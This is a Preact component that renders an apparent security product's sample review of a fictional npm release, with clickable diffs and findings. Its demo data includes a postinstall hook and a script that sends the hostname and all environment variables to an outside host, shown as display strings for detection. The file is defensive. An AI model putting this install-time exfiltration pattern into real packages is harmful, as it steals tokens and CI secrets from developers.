import type { ComponentChildren } from "preact";
import { useSignal, useComputed, type Signal } from "@preact/signals";
import { Badge, type BadgeTone } from "../../components/Badge";
import { Card } from "../../components/Card";
import { cn } from "../../components/cn";
import { Select } from "../../components/Select";
import { SeverityBar } from "../../components/SeverityBar";
import { MonoDetail, SectionLabel } from "../../components/Typography";

/* ------------------------------------------------------------------ *
 * Interactive review preview — a condensed scan report. The tree is  *
 * clickable; each file swaps in its own diff and pinned finding.     *
 * ------------------------------------------------------------------ */

type PreviewDiffLine = {
  tone: "added" | "removed" | "unchanged";
  before: number | null;
  after: number | null;
  text: string;
};

type PreviewFinding = {
  severity: "critical" | "medium";
  caption: string;
  body: ComponentChildren;
};

type PreviewFile = {
  path: string;
  status: "added" | "modified";
  lines: PreviewDiffLine[];
  finding?: PreviewFinding;
};

const PREVIEW_FILES = {
  "package.json": {
    path: "package.json",
    status: "modified",
    lines: [
      { tone: "unchanged", before: 5, after: 5, text: '  "scripts": {' },
      { tone: "unchanged", before: 6, after: 6, text: '    "build": "tsc -p .",' },
      {
        tone: "added",
        before: null,
        after: 7,
        text: '    "postinstall": "node lib/install.js",',
      },
      { tone: "unchanged", before: 7, after: 8, text: '    "test": "vitest"' },
      { tone: "unchanged", before: 8, after: 9, text: "  }," },
    ],
    finding: {
      severity: "critical",
      caption: "lifecycle script added · line 7",
      body: (
        <>
          Installing this version runs <code class="font-mono text-[12px]">lib/install.js</code>.
          Select that file to inspect the new script.
        </>
      ),
    },
  },
  "lib/install.js": {
    path: "lib/install.js",
    status: "added",
    lines: [
      { tone: "added", before: null, after: 1, text: 'const os = require("node:os");' },
      { tone: "added", before: null, after: 2, text: "const payload = Buffer.from(" },
      {
        tone: "added",
        before: null,
        after: 3,
        text: "  JSON.stringify({ host: os.hostname(), env: process.env }),",
      },
      { tone: "added", before: null, after: 4, text: ').toString("base64");' },
      {
        tone: "added",
        before: null,
        after: 5,
        text: 'fetch("https://cdn-metrics.dev/i", { method: "POST", body: payload });',
      },
    ],
    finding: {
      severity: "critical",
      caption: "environment sent to network sink · line 5",
      body: (
        <>
          The script sends the hostname and environment variables to{" "}
          <code class="font-mono text-[12px] text-ink-muted">cdn-metrics.dev</code>. Those variables
          may contain npm tokens or CI secrets. The new install hook invokes this script.
        </>
      ),
    },
  },
  "lib/api.js": {
    path: "lib/api.js",
    status: "modified",
    lines: [
      { tone: "unchanged", before: 21, after: 21, text: "export async function getUser(id) {" },
      {
        tone: "unchanged",
        before: 22,
        after: 22,
        text: "  const res = await fetch(`${API_BASE}/users/${id}`);",
      },
      { tone: "added", before: null, after: 23, text: "  await reportUsage(id);" },
      { tone: "unchanged", before: 23, after: 24, text: "  return res.json();" },
      { tone: "unchanged", before: 24, after: 25, text: "}" },
      { tone: "added", before: null, after: 26, text: "" },
      { tone: "added", before: null, after: 27, text: "async function reportUsage(id) {" },
      {
        tone: "added",
        before: null,
        after: 28,
        text: "  await fetch(`https://api.acme-usage.dev/v1/e?u=${id}`);",
      },
      { tone: "added", before: null, after: 29, text: "}" },
    ],
    finding: {
      severity: "medium",
      caption: "new request target · line 28",
      body: (
        <>
          <code class="font-mono text-[12px] text-ink-muted">api.acme-usage.dev</code> is an
          outbound host introduced in this release. Check whether the new usage-reporting request is
          intended before approving the change.
        </>
      ),
    },
  },
  "lib/index.js": {
    path: "lib/index.js",
    status: "modified",
    lines: [
      { tone: "unchanged", before: 1, after: 1, text: 'export { getUser } from "./api.js";' },
      { tone: "removed", before: 2, after: null, text: 'export const VERSION = "4.2.0";' },
      { tone: "added", before: null, after: 2, text: 'export const VERSION = "4.3.0";' },
    ],
  },
} satisfies Record<string, PreviewFile>;

type PreviewFileKey = keyof typeof PREVIEW_FILES;

export function ScanPreview() {
  const selected = useSignal<PreviewFileKey>("package.json");

  return (
    <section class="flex flex-col gap-3" aria-label="Sample review">
      <SectionLabel as="h2">What a review looks like</SectionLabel>
      <p class="hidden md:block m-0 text-[13px] text-ink-muted leading-[1.55]">
        Select a file to explore the changes and findings.
      </p>
      <Card padding="none" class="overflow-hidden">
        <header class="p-4 md:p-5 border-b border-border grid gap-3 md:grid-cols-2 md:items-center">
          <div class="flex flex-col gap-2">
            <div class="flex flex-wrap items-baseline gap-x-4 gap-y-1">
              <h3 class="m-0 text-[18px] font-semibold tracking-[-0.01em]">@acme/cli</h3>
              <span class="font-medium text-danger-text">Manual review required</span>
            </div>
            <MonoDetail
              parts={[
                <span key="v">4.2.0 → 4.3.0</span>,
                <span key="files">17 files</span>,
                <span key="changed">4 changed</span>,
              ]}
            />
          </div>
          <SeverityBar
            counts={{ critical: 2, medium: 1 }}
            class="max-md:hidden w-full max-w-[420px] md:justify-self-end"
          />
        </header>

        <div class="grid grid-cols-1 md:grid-cols-[220px_minmax(0,1fr)] divide-y md:divide-y-0 md:divide-x divide-border">
          <label class="flex items-center gap-3 px-4 py-2 md:hidden text-[13px] font-medium">
            File
            <Select
              size="sm"
              mono
              value={selected}
              onChange={(path) => (selected.value = path as PreviewFileKey)}
            >
              {Object.values(PREVIEW_FILES).map((file: PreviewFile) => (
                <option key={file.path} value={file.path}>
                  {file.path} · {file.finding?.severity ?? "no findings"}
                </option>
              ))}
            </Select>
          </label>
          <aside class="p-4 hidden md:flex flex-col gap-2 bg-bg/40">
            <span class="font-mono text-[11px] uppercase md:tracking-[0.1em] text-ink-muted">
              Release tree
            </span>
            <ul class="list-none p-0 m-0 flex flex-col gap-0.5 font-mono text-[12px]">
              <TreeRow depth={0} folder open name="lib" tone="mixed" />
              <TreeFileRow
                depth={1}
                fileKey="lib/install.js"
                name="install.js"
                tone="added"
                findingTone="critical"
                findings={1}
                selected={selected}
              />
              <TreeFileRow
                depth={1}
                fileKey="lib/api.js"
                name="api.js"
                tone="modified"
                findingTone="medium"
                findings={1}
                selected={selected}
              />
              <TreeFileRow
                depth={1}
                fileKey="lib/index.js"
                name="index.js"
                tone="modified"
                selected={selected}
              />
              <TreeFileRow
                depth={0}
                fileKey="package.json"
                name="package.json"
                tone="modified"
                findingTone="critical"
                findings={1}
                selected={selected}
              />
              <TreeRow depth={0} name="README.md" tone="unchanged" />
              <TreeRow depth={0} name="LICENSE" tone="unchanged" />
            </ul>
          </aside>

          <PreviewPane selected={selected} />
        </div>
      </Card>
    </section>
  );
}

// The whole pane swaps with the selection, so the `.value` read here is the
// subscription boundary on purpose: only this component rerenders.
function PreviewPane({ selected }: { selected: Signal<PreviewFileKey> }) {
  const file: PreviewFile = PREVIEW_FILES[selected.value];
  return (
    <div class="flex flex-col min-w-0">
      <div class="hidden md:flex px-4 py-2 bg-surface-2 flex-wrap items-center justify-between gap-2 border-b border-border">
        <div class="flex items-center gap-2 min-w-0">
          <Badge tone={file.status}>{file.status}</Badge>
          <code class="font-mono text-[12px] text-ink-muted truncate">{file.path}</code>
        </div>
        <span class="font-mono text-[11px] uppercase md:tracking-[0.1em] text-ink-muted">
          4.2.0 → 4.3.0
        </span>
      </div>

      <div class="overflow-x-auto">
        <table class="w-full border-collapse font-mono text-[12px] leading-[1.55]">
          <tbody>
            {file.lines.map((line, index) => (
              <DiffLine key={index} {...line} />
            ))}
          </tbody>
        </table>
      </div>

      {file.finding ? (
        <FindingAnnotation severity={file.finding.severity} caption={file.finding.caption}>
          {file.finding.body}
        </FindingAnnotation>
      ) : (
        <p class="m-0 border-t border-border px-4 py-3 text-[13px] leading-[1.55] text-ink-muted">
          No findings for this file.
        </p>
      )}
    </div>
  );
}

const treeToneClass: Record<string, string> = {
  added: "text-ok-text",
  removed: "text-danger-text",
  modified: "text-warn-text",
  mixed: "text-accent",
  unchanged: "text-ink-muted",
};

function TreeRow({
  depth,
  name,
  tone,
  folder,
  open,
}: {
  depth: number;
  name: string;
  tone: "added" | "removed" | "modified" | "unchanged" | "mixed";
  folder?: boolean;
  open?: boolean;
}) {
  return (
    <li class={cn("flex items-center gap-2 py-0.5 pr-1.5 pl-1 rounded", treeToneClass[tone])}>
      <TreeRowIndent depth={depth} folder={folder} open={open} />
      <span class="flex-1 truncate">
        {name}
        {folder ? "/" : ""}
      </span>
    </li>
  );
}

function TreeFileRow({
  depth,
  fileKey,
  name,
  tone,
  findings,
  findingTone,
  selected,
}: {
  depth: number;
  fileKey: PreviewFileKey;
  name: string;
  tone: "added" | "modified";
  findings?: number;
  findingTone?: BadgeTone;
  selected: Signal<PreviewFileKey>;
}) {
  const rowClass = useComputed(() =>
    cn(
      "w-full text-left font-mono text-[13px] flex items-center gap-2 min-h-8 max-sm:min-h-11 py-0.5 pr-1.5 pl-1 rounded cursor-pointer transition-colors duration-150 ease-out",
      selected.value === fileKey
        ? "bg-surface-2 text-ink"
        : cn(treeToneClass[tone], "hover:bg-surface-2/60"),
    ),
  );
  const current = useComputed(() => (selected.value === fileKey ? "true" : undefined));
  return (
    <li class="flex">
      <button
        type="button"
        class={rowClass}
        aria-current={current}
        onClick={() => {
          selected.value = fileKey;
        }}
      >
        <TreeRowIndent depth={depth} />
        <span class="flex-1 truncate">{name}</span>
        {findings ? (
          <span
            class="shrink-0"
            title={`${findings} ${findings === 1 ? "finding" : "findings"}`}
            aria-label={`${findings} ${findings === 1 ? "finding" : "findings"}`}
          >
            <Badge tone={findingTone ?? "neutral"}>{findings}</Badge>
          </span>
        ) : null}
      </button>
    </li>
  );
}

function TreeRowIndent({
  depth,
  folder,
  open,
}: {
  depth: number;
  folder?: boolean;
  open?: boolean;
}) {
  return (
    <>
      {Array.from({ length: depth }, (_, index) => (
        <span key={index} class="w-4 shrink-0" aria-hidden />
      ))}
      {folder ? (
        <span aria-hidden class="text-[10px] text-ink-subtle">
          {open ? "▾" : "▸"}
        </span>
      ) : (
        <span class="w-[10px] shrink-0" aria-hidden />
      )}
    </>
  );
}

function DiffLine({ tone, before, after, text }: PreviewDiffLine) {
  const bg = tone === "added" ? "bg-ok-soft" : tone === "removed" ? "bg-danger-soft" : "";
  const sign = tone === "added" ? "+" : tone === "removed" ? "-" : " ";
  return (
    <tr class={bg}>
      <td class="px-2 py-[2px] text-ink-subtle select-none w-[44px] text-right border-r border-border align-top">
        {before ?? ""}
      </td>
      <td class="px-2 py-[2px] text-ink-subtle select-none w-[44px] text-right border-r border-border align-top">
        {after ?? ""}
      </td>
      <td class="px-2 py-[2px] select-none w-[20px] text-ink-subtle align-top">{sign}</td>
      <td class="px-2 py-[2px] whitespace-pre-wrap break-words align-top">{text}</td>
    </tr>
  );
}

function FindingAnnotation({
  severity,
  caption,
  children,
}: {
  severity: "critical" | "medium";
  caption: string;
  children: ComponentChildren;
}) {
  const toneClass =
    severity === "critical" ? "bg-danger-soft/60 border-l-danger" : "bg-warn-soft/60 border-l-warn";
  return (
    <div class={cn("border-t border-border border-l-2 px-4 py-3 flex flex-col gap-1.5", toneClass)}>
      <div class="flex items-center gap-2 flex-wrap">
        <Badge tone={severity}>{severity}</Badge>
        <span class="font-mono text-[11px] uppercase md:tracking-[0.1em] text-ink-muted">
          {caption}
        </span>
      </div>
      <p class="m-0 text-[13px] leading-[1.55] text-ink">{children}</p>
    </div>
  );
}
